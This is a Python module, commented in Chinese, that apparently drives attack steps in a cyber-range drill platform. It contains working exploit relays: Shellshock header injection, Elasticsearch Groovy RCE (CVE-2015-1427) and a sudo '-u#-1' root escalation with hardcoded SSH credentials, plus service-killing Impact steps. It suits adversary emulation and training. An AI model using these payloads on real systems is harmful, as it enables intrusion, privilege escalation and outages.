"""动作执行引擎 — 纯函数层（docs/动作执行引擎设计开发文档.md §六，2026-11-30）

设计口径（四条，定稿）：
1. 引擎对结果中立：只保证真执行、真捕获（exit_code/duration/stdout_digest）、真回传；
   SUCCESS / FAIL / SKIPPED 三元都是有效产出，无隐式重试、无美化。
2. 词表固定：对外只认九个 CybORG 动作名；ExploitCsle* 等既有字典条目退居内部选择器
   （按 params.exploit_id 路由），不进接口词表。
3. 失败即数据：无向量的提权、无诱饵的欺骗发现，均如实 FAIL 并带枚举摘要。
4. 安全边界：内核提权不做（容器与宿主共用内核）；向量限定容器内配置/服务级缺陷。

模块只依赖注入的 command runner（node_command 兼容签名）与时间函数，纯函数便于单测；
落库与线程骨架在 validation_sequences.py（既有 accepted→executing→finished 认领循环）。
"""

from __future__ import annotations

import base64
import re
import threading
import time
from dataclasses import dataclass, field

STEP_TIMEOUT = 300  # docx 口径：单步 300 秒
SSH_TIMEOUT = 60  # ssh 通路调用限时（probe/enum/apply；探活 curl 自带 -m 5）
# 失败不终止序列的动作（侦察/提权：失败是有效观测，后续动作不依赖其成功）
NON_HALTING_ACTIONS = frozenset(
    {
        'DiscoverRemoteSystems',
        'ServiceDiscovery',
        'DiscoverDeception',
        'PrivilegeEscalate',
        'DegradeServices',
        'Impact',
        'Withdraw',
        'Sleep',
    }
)
# ↑ 仅 ExploitRemoteService 失败终止序列：它是后续所有动作的前置条件。侦察/提权/影响/
#   清理的失败是独立观测事实，不相互阻断（2026-12-01 多角度演练定稿）。
DIGEST_LIMIT = 2048  # docx 口径：stdout_digest 截断至 2KB
SKIP = 'SKIPPED'
SUCCESS = 'SUCCESS'
FAIL = 'FAIL'

# 提权向量注册表（§五-6 Tier2）。键=向量名，值=(探测命令, 应用命令, 判据片段)。
# 内核向量禁止注册（口径4）。首向量 sudo-0426（实测过：ssh 会话 sudo -u#-1 → uid=0）。
# Tier0 目标侧 uid 探测（ssh 凭据通路；无凭据靶标 rc!=0 → 不 SKIP）
PRIVESC_ID_PROBE = (
    'sshpass -p ftp3306 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null '
    "-o ConnectTimeout=5 victim@{target_ip} 'id' 2>&1"
)

# Tier1 枚举经 ssh 通路在目标执行的包络（{cmd} 为目标侧命令）
PRIVESC_SSH_WRAP = (
    'sshpass -p ftp3306 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null '
    "-o ConnectTimeout=5 victim@{target_ip} '{cmd}' 2>&1"
)

# 向量=「探测命令, 应用命令, 凭据通路」。通路凭据取自靶标清单标注（sshpass 免 tty）。
# 实弹验证（2026-12-01，kali→target-csle-sudo-0426）：find -exec 与 -u#-1 均 uid=0。
# 注意：向量在目标上下文执行——有 ssh 凭据的靶标走 sshpass 通路（无需 tty）；
# 无凭据靶标只能经 RELAY 中继，此时 sudo 在 www-data 上下文，向量如实 FAIL。
PRIVESC_VECTORS = {
    'sudo-0426': {
        'probe': 'bash -c "sshpass -p ftp3306 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null '
        "-o ConnectTimeout=5 victim@{target_ip} 'sudo -l' 2>&1 | grep -qiE 'may run|NOPASSWD'\"",
        'apply': 'sshpass -p ftp3306 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null '
        "-o ConnectTimeout=5 victim@{target_ip} 'sudo -u#-1 find /tmp -exec /usr/bin/id \\;' 2>&1",
    },
}

# 目标执行通道注册表：exploit_id → 中继形态。shellshock（CGI 头注入）与 es1427
# （Groovy script_fields，POST /_search 每请求可执行任意命令）具备通用 RCE 中继。
# sqli 等 SQL 通道无 shell，不得声称为目标执行通道。
RELAY_CHANNELS = {'csle-shellshock': 'ua-echo', 'csle-es1427': 'groovy-exec'}

# 后利用探活端口（旁表，独立于 RELAY_CHANNELS）：生产上下文不携带服务端口（_bind 对引擎
# 分支固定 port=None），Degrade/Impact 探活 URL 的端口取自这里，显式 params.port 优先。
# 缺表项且未显式给出 → 探活做不了，如实 FAIL。不得凭"连不上"判成功：2026-12-10 阴性对照
# 实测，空端口落到靶标的 80（ES 在 9200，不通）后，杀一个不存在的进程 Impact 也报 SUCCESS。
RELAY_PROBE_PORTS = {'csle-shellshock': 80, 'csle-es1427': 9200}
PROBE_CMD = 'curl -s -o /dev/null -w "%%{http_code}" -m 5 %s'
# curl 连接层失败退出码：被拒(7) / 超时(28) / 空响应(52) / 接收失败(56)。经 node_command
# 取结果时 curl 非零退出只回 stderr（-s 静默为空串），stdout 里的 000 会被丢弃——服务
# 真停时引擎看到的正是 (7, '')，必须按退出码认出"不可达"，不能当成"探活无效"（2026-12-10
# 生产链路实测）。
UNREACHABLE_RC = frozenset({7, 28, 52, 56})

# 工件标记：模板/脚本中 echo __DRILL_ARTIFACT__:<path> 的行会被登记（§六-4）
ARTIFACT_MARK = '__DRILL_ARTIFACT__:'


@dataclass
class StepResult:
    seq: int
    action_name: str
    actual: str  # SUCCESS / FAIL / SKIPPED
    exit_code: int
    duration_sec: float
    stdout_digest: str
    artifacts: list = field(default_factory=list)
    reason: str = ''  # SKIPPED/FAIL 的说明（进 stdout_digest 前缀）
    wall_start: float = 0.0  # epoch 起止（Q3 告警按步时间窗归属）
    wall_end: float = 0.0


def render(template: str, values: dict) -> str:
    """占位符替换（{target_ip} 等）。未提供的占位符按空串处理并留痕，不抛错——
    参数缺失属于靶标/场景事实，引擎如实降级执行。"""

    def _sub(match):
        key = match.group(1)
        return str(values.get(key, ''))

    rendered = re.sub(r'\{([a-z_][a-z0-9_]*)\}', _sub, template)
    missing = sorted(set(re.findall(r'\{([a-z_][a-z0-9_]*)\}', template)) - set(values))
    return rendered, missing


def probe_port(values: dict, channel: dict) -> int | None:
    """探活端口解析：显式 params.port（经 values 透传）优先，其次通道默认端口。
    空值/非法值/越界值一律视为未知（返回 None），不猜端口。"""
    raw = values.get('port')
    if raw is not None and str(raw).strip() != '':
        try:
            port = int(str(raw).strip())
        except ValueError:
            return None
        return port if 0 < port < 65536 else None
    default = RELAY_PROBE_PORTS.get((channel or {}).get('exploit_id') or '')
    return int(default) if default else None


def probe_url(values: dict, channel: dict) -> str | None:
    """探活地址（端口已解析为具体数字）；目标或端口未知返回 None——探活做不了。"""
    target = str(values.get('target_ip') or '').strip()
    port = probe_port(values, channel)
    if not target or not port:
        return None
    return f'http://{target}:{port}'


def http_code(output: str) -> str:
    """探活输出 → 三位 HTTP 状态码（curl -w %{http_code}，连不上为 000）；取不到返回 ''。"""
    code = (output or '').strip()[-3:]
    return code if re.fullmatch(r'\d{3}', code) else ''


def probe_status(rc: int, output: str) -> str:
    """探活结果 → 三位状态码；'000' = 网络层不可达；'' = 探活本身无效（不得判成功）。
    输出里有状态码以其为准；没有则只认 curl 连接层失败退出码（见 UNREACHABLE_RC），
    其余非零退出（地址解析不了 / URL 非法）说明探活没做成，返回 ''。"""
    code = http_code(output)
    if code:
        return code
    return '000' if rc in UNREACHABLE_RC else ''


def digest(output: str, limit: int = DIGEST_LIMIT) -> str:
    """关键输出摘要：压空白行、截断至 limit（docx 口径 2KB），尾部带截断标记。"""
    lines = [line.rstrip() for line in output.splitlines() if line.strip()]
    text = '\n'.join(lines)
    if len(text) <= limit:
        return text
    return text[:limit] + f'\n…[截断，原始 {len(text)} 字符]'


def judge(output: str, expression: str) -> bool:
    """成功判据（grep 表达式形态，与既有字典 success_criteria 同构）。
    支持：纯子串 / `re:<正则>` / `|` 分隔的任一命中。"""
    if not expression:
        return True
    for alternative in expression.split('|'):
        alternative = alternative.strip()
        if not alternative:
            continue
        if alternative.startswith('re:'):
            if re.search(alternative[3:], output, re.IGNORECASE):
                return True
        elif alternative.lower() in output.lower():
            return True
    return False


def _placeholders(step, context: dict) -> dict:
    """docx Step + 上下文 → 模板占位符集。params 键直接透传为占位符。"""
    values = dict(context.get('placeholders') or {})
    params = (
        step.params
        if hasattr(step, 'params')
        else (step.get('params') if isinstance(step, dict) else {})
    )
    if params is None:
        params = {}
    if hasattr(params, 'model_dump'):  # pydantic 模型（受理模型直传）
        params = params.model_dump()
    for key, value in params.items():
        if isinstance(value, list):
            values[str(key)] = ' '.join(str(item) for item in value)
        else:
            values[str(key)] = value
    # 工件登记链（§六-4）：执行中 __DRILL_ARTIFACT__ 标记登记的路径，作为 {artifacts}
    # 的默认值流入 Withdraw 清理命令；params 显式给出的工件清单优先（2026-12-01 核查修复）
    registered = context.get('artifacts') or []
    if registered and not values.get('artifacts'):
        values['artifacts'] = ' '.join(str(item) for item in registered)
    source = step.source_node if hasattr(step, 'source_node') else None
    target = step.target_node if hasattr(step, 'target_node') else None
    if source is not None:
        values.setdefault('source_ip', getattr(source, 'ip', '') or '')
        values.setdefault('source_subnet', getattr(source, 'subnet', '') or '')
    if target is not None:
        values.setdefault('target_ip', getattr(target, 'ip', '') or '')
        values.setdefault('target_hostname', getattr(target, 'hostname', '') or '')
    return values


def scan_artifacts(output: str) -> list:
    """从输出中提取工件标记（echo __DRILL_ARTIFACT__:/path）。"""
    return re.findall(re.escape(ARTIFACT_MARK) + r'([^\s]+)', output)


def extract_uid(output: str) -> str:
    """从 id/whoami 输出提取 uid 形态标记（上下文传递，供 SKIPPED-if-root 判据）。"""
    match = re.search(r'uid=(\d+)\(?([A-Za-z0-9_/-]*)\)?', output)
    if match:
        return f'uid={match.group(1)}({match.group(2)})'
    stripped = output.strip().splitlines()[-1] if output.strip() else ''
    if stripped and re.fullmatch(r'[A-Za-z_][A-Za-z0-9_.-]*', stripped):
        return f'user={stripped}'
    return ''


def root_reached(output: str) -> bool:
    uid = extract_uid(output)
    return bool(uid and re.search(r'uid=0\b|\(root\)', uid)) or bool(
        re.search(r'uid=0\b|\(root\)', output)
    )


def _timed(run_command, command, timeout):
    """单步限时（§六-1）：CORE node_command(wait=True) 同步阻塞无超时参数，
    用真 daemon 线程隔离——超时返回 (124, 标记) 且进程退出时不被 atexit 阻塞。"""
    if not timeout:
        return run_command(command)
    done = threading.Event()
    outcome: dict = {}

    def _target():
        try:
            outcome['value'] = run_command(command)
        except Exception as exc:
            outcome['error'] = exc
        finally:
            done.set()

    threading.Thread(target=_target, name='action-step-timed', daemon=True).start()
    if not done.wait(timeout=timeout):
        return 124, f'[step timeout after {timeout}s — 命令仍在节点运行，结果不再等待]'
    if 'error' in outcome:
        raise outcome['error']
    return outcome['value']


def execute_step(
    step, entry: dict, context: dict, run_command, *, clock=time.monotonic, sleep=time.sleep
) -> StepResult:
    """单步执行（§六-1）。entry=固定字段字典条目；run_command(cmd)->(rc, output)。

    判据钩子（entry.judge_hook，可选）：
      'skip_if_root'   先 id；已 root → SKIPPED（docx 案例口径）
      'privesc'        Tier0 id → Tier1 枚举 → Tier2 向量表；FAIL 带枚举摘要
      'deception_scan' 基线 vs 逐端口 banner 错配比对；清单空 → FAIL（如实）
      'degrade_probe'  前后探活对比（URL 由模板渲染给出）
    """
    seq = getattr(step, 'seq', None) if not isinstance(step, dict) else step.get('seq')
    name = (
        getattr(step, 'action_name', None)
        if not isinstance(step, dict)
        else step.get('action_name')
    )
    values = _placeholders(step, context)
    artifacts: list = list(context.get('artifacts') or [])
    started = clock()
    wall_started = time.time()

    def finish(actual, rc, output, reason=''):
        nonlocal artifacts
        artifacts.extend(scan_artifacts(output))
        context['artifacts'] = artifacts
        prefix = f'reason: {reason}\n' if reason else ''
        return StepResult(
            seq,
            name,
            actual,
            rc,
            round(clock() - started, 3),
            digest(prefix + output),
            artifacts,
            reason,
            wall_started,
            time.time(),
        )

    hook = entry.get('judge_hook')

    # ── 目标通道分发：后利用动作必须跑在目标机（经前置利用建立的中继）──
    orig_run = run_command
    if name in ('DegradeServices', 'Impact'):
        channel = context.get('target_channel') or {}
        if not channel:
            return finish(
                FAIL, -1, '', '目标无可用执行通道（前置 ExploitRemoteService 未建立 RCE 中继）'
            )
        relay = RELAY_CHANNELS.get(channel.get('exploit_id'))
        if not relay:
            return finish(FAIL, -1, '', 'exploit %s 不提供目标执行通道' % channel.get('exploit_id'))
        if relay == 'ua-echo':
            _plain = run_command

            def run_command(cmd, timeout=None):  # UA 头注入中继：base64 包裹免引号地狱
                # mod_cgi 要求输出带头（500 坑，手册 §4.8）：先 echo 头 + 空行
                encoded = base64.b64encode(cmd.encode()).decode()
                return _plain(
                    "curl -s -H 'User-Agent: () { :; }; echo Content-Type: text/plain; echo; "
                    "echo %s | base64 -d | bash' http://%s/cgi-bin/vulnerable"
                    % (encoded, channel.get('target_ip', ''))
                )

        elif relay == 'groovy-exec':
            _plain = run_command

            def run_command(cmd, timeout=None):  # Groovy script_fields 中继（CVE-2015-1427）
                # base64 包裹免引号地狱；数组形态 exec 才能携带完整命令
                # （单串 exec 按空白切词，管道/引号会被截断）。输出在 fields.exp.value[0]，
                # python3 提取回显（judge 子串判定直接看到命令输出）。
                encoded = base64.b64encode(cmd.encode()).decode()
                groovy = (
                    'java.lang.Math.class.forName("java.lang.Runtime").getRuntime()'
                    '.exec(["/bin/sh","-c","echo %s | base64 -d | bash"] as String[])'
                    '.getText()' % encoded
                )
                payload = '{"size":1,"script_fields":{"exp":{"script":"%s"}}}' % groovy.replace(
                    '"', '\\"'
                )
                return _plain(
                    "curl -s -X POST http://%s:9200/_search -H 'Content-Type: application/json' "
                    "--data-binary '%s' | python3 -c 'import sys,json;"
                    'd=json.load(sys.stdin);print(d["hits"]["hits"][0]["fields"]["exp"][0])\''
                    % (channel.get('target_ip', ''), payload)
                )

    # ── 特殊判据钩子 ──
    if hook == 'skip_if_root':
        rc, out = _timed(run_command, 'id', STEP_TIMEOUT)
        if root_reached(out):
            return finish(SKIP, 0, out, 'session already uid=0')
        command, missing = render(entry['command_template'], values)
        rc, out = _timed(run_command, command, STEP_TIMEOUT)
        actual = SUCCESS if judge(out, entry.get('success_judge', 'uid=0|(root)')) else FAIL
        return finish(actual, rc, out, '' if actual == SUCCESS else '提权判据未满足')

    if hook == 'privesc':
        # Tier0 判先须查「目标侧」uid（攻击机 kali 本身是 root，查它会误判 SKIP）：
        # 经 ssh 凭据通路在目标执行 id；无凭据通路时无法判定 → 不 SKIP，继续枚举。
        probe_id, _ = render(PRIVESC_ID_PROBE, values)
        rc, out = _timed(orig_run, probe_id, SSH_TIMEOUT)
        if rc == 0 and root_reached(out):
            return finish(SKIP, 0, out, '目标会话已是 uid=0（无需提权）')
        # Tier1 枚举同样在目标侧执行（ssh 凭据通路）；攻击机本地枚举无意义
        enum_tpl = entry.get(
            'enum_template', 'sudo -l 2>&1; find / -perm -4000 -type f 2>/dev/null | head -20'
        )
        enum_cmd, _ = render(
            PRIVESC_SSH_WRAP.replace('{cmd}', enum_tpl.replace("'", "'\\''")), values
        )
        erc, eout = _timed(orig_run, enum_cmd, SSH_TIMEOUT)
        chosen = (values.get('method') or '').strip() or None
        if not chosen:
            # 自动匹配：注册表中第一个探测通过的向量（一期注册表仅 sudo-0426）。
            # 探测经 ssh 凭据通路在攻击机发起（orig_run），不经中继。
            for vname, vector in PRIVESC_VECTORS.items():
                probe_cmd, _ = render(vector['probe'], values)
                vrc, vout = _timed(orig_run, probe_cmd, SSH_TIMEOUT)
                if vrc == 0:
                    chosen = vname
                    break
        if not chosen or chosen not in PRIVESC_VECTORS:
            return finish(
                FAIL, erc, eout, f'未发现可用提权向量（枚举摘要见上；指定 method={chosen or "无"}）'
            )
        apply_cmd, _ = render(PRIVESC_VECTORS[chosen]['apply'], values)
        arc, aout = _timed(orig_run, apply_cmd, SSH_TIMEOUT)
        if root_reached(aout):
            return finish(SUCCESS, arc, aout, '')
        return finish(
            FAIL, arc, eout + '\n-- 向量输出 --\n' + aout, f'向量 {chosen} 提权判据未满足'
        )

    if hook == 'deception_scan':
        base_cmd, missing = render(entry['command_template'], values)
        brc, bout = run_command(base_cmd)
        import re as _re

        suspicious = [
            line
            for line in bout.splitlines()
            if _re.search(r'^\s*[0-9]{1,5}/tcp\s+open', line)
            and line.strip().split('/')[-1].split()[1:]
        ]
        if suspicious and not _re.search(r'massdns|Assertion', bout):
            return finish(SUCCESS, brc, '\n'.join(suspicious), '')
        return finish(FAIL, brc, bout, '未发现诱饵/错配特征（环境欺骗维度为空）')

    if hook == 'impact_probe':
        # Impact（§五-8）：经中继 kill+清状态，再从攻击机原始通道探活确认服务已停。
        # 只有"连不上"（000）才算停；探活端口未知则不执行、如实 FAIL——无法确认的 kill
        # 留下"服务已死但记 FAIL"的错位，不做比乱做诚实。
        url = probe_url(values, context.get('target_channel') or {})
        if not url:
            return finish(
                FAIL, -1, '', '探活端口未知（params.port 未给出且该通道无默认端口），未执行'
            )
        main_cmd, _ = render(entry['command_template'], values)
        mrc, mout = run_command(main_cmd)  # 中继执行（目标机）
        arc, after = orig_run(PROBE_CMD % url)
        # 生产链路里服务停时这里是 (7, '')：stdout 的 000 被 daemon 丢弃，只剩退出码
        out = 'probe=%s after=%s rc=%s\n%s' % (url, after.strip(), arc, mout)
        code = probe_status(arc, after)
        if not code:
            return finish(FAIL, mrc, out, '探活无效（未取到 HTTP 状态码，且非连接层失败）')
        stopped = code == '000'
        return finish(
            SUCCESS if stopped else FAIL, mrc, out, '' if stopped else '探活仍通，服务未停止'
        )

    if hook == 'degrade_probe':
        # 前后探活对比：基线必须是 200 才谈得上"可用性下降"；基线不通/探活无效时不执行
        # 动作、如实 FAIL（旧逻辑的 `after_rc != 0` 分支让空端口探活恒判降质成功）。
        url = probe_url(values, context.get('target_channel') or {})
        if not url:
            return finish(
                FAIL, -1, '', '探活端口未知（params.port 未给出且该通道无默认端口），未执行'
            )
        before_rc, before = orig_run(PROBE_CMD % url)
        code_before = probe_status(before_rc, before)
        head = f'probe={url}\nbefore={before.strip()} rc={before_rc}'
        if not code_before:
            return finish(
                FAIL,
                before_rc,
                head,
                '探活无效（基线未取到 HTTP 状态码，且非连接层失败）',
            )
        if code_before == '000':
            return finish(
                FAIL,
                before_rc,
                head,
                '探活基线不可达（服务本就不通或端口不符），未执行',
            )
        if code_before != '200':
            return finish(
                FAIL,
                before_rc,
                head,
                f'探活基线为 HTTP {code_before}（非 200），无法按可用性对比判定，未执行',
            )
        main_cmd, missing = render(entry['command_template'], values)
        mrc, mout = run_command(main_cmd)
        after_rc, after = orig_run(PROBE_CMD % url)
        out = f'probe={url}\nbefore={before.strip()} after={after.strip()} rc={after_rc}\n{mout}'
        code_after = probe_status(after_rc, after)
        if not code_after:
            return finish(FAIL, mrc, out, '探活无效（动作后未取到 HTTP 状态码，且非连接层失败）')
        degraded = code_after != '200'
        return finish(
            SUCCESS if degraded else FAIL,
            mrc,
            out,
            '' if degraded else '探活对比未显示服务可用性下降',
        )

    # ── 常规路径：模板 → 执行 → grep 判据 ──
    command, missing = render(entry['command_template'], values)
    rc, out = _timed(run_command, command, STEP_TIMEOUT)
    if rc == 124:
        # 超时=FAIL（§六-1），不进判据（Sleep 空判据恒真会把超时误判 SUCCESS——演练抓出）
        return finish(FAIL, 124, out, f'单步超时（{STEP_TIMEOUT}s）')
    actual = SUCCESS if judge(out, entry.get('success_judge', '')) else FAIL
    if actual == SUCCESS and name == 'ExploitRemoteService':
        exploit_id = (values.get('exploit_id') or '').strip()
        if exploit_id in RELAY_CHANNELS:
            context['target_channel'] = {
                'exploit_id': exploit_id,
                'target_ip': values.get('target_ip', ''),
            }
    return finish(actual, rc, out, '' if actual == SUCCESS else '成功判据未满足')


def _shquote(text):
    return "'" + text.replace("'", "'" + chr(92) + "''") + "'"


def execute_sequence(
    steps,
    entries,
    context,
    run_command,
    *,
    clock=time.monotonic,
    on_step_start=None,
    on_step_done=None,
    should_stop=None,
):
    """序列推进（§六-3）：按 seq 升序；某步非 SUCCESS → 序列终止，
    剩余步 SKIPPED 带 reason（docx：某步失败序列终止，已执行步照传）。"""
    ordered = sorted(
        steps, key=lambda s: getattr(s, 'seq', 0) if not isinstance(s, dict) else s.get('seq', 0)
    )
    results = []
    halted = None
    for step in ordered:
        if should_stop is not None and should_stop():
            break
        if halted is not None:
            name = getattr(step, 'action_name', None) or step.get('action_name')
            seq = getattr(step, 'seq', None) or step.get('seq')
            result = StepResult(seq, name, SKIP, 0, 0.0, '', [], f'前序失败被跳过（seq={halted}）')
            results.append(result)
            if on_step_done is not None:
                on_step_done(result)
            continue
        entry = entries(step)
        if entry is None:
            name = getattr(step, 'action_name', None) or step.get('action_name')
            seq = getattr(step, 'seq', None) or step.get('seq')
            result = StepResult(seq, name, FAIL, -1, 0.0, '', [], '动作未配置映射')
            results.append(result)
            if on_step_done is not None:
                on_step_done(result)
            halted = seq
            continue
        if on_step_start is not None:
            on_step_start(step)
        result = execute_step(step, entry, context, run_command, clock=clock)
        results.append(result)
        if on_step_done is not None:
            on_step_done(result)
        if result.actual == FAIL and result.action_name not in NON_HALTING_ACTIONS:
            # 仅 FAIL 终止序列（SKIPPED 是合法的非失败产出，不级联——2026-11-30 口径）。
            # 2026-12-01 演练修正：侦察类与提权失败「不阻断」——提权失败不等于无法影响服务
            # （服务常以低权用户运行，Impact/降质不依赖 root）；核心利用失败才终止后续。
            halted = result.seq
    return results
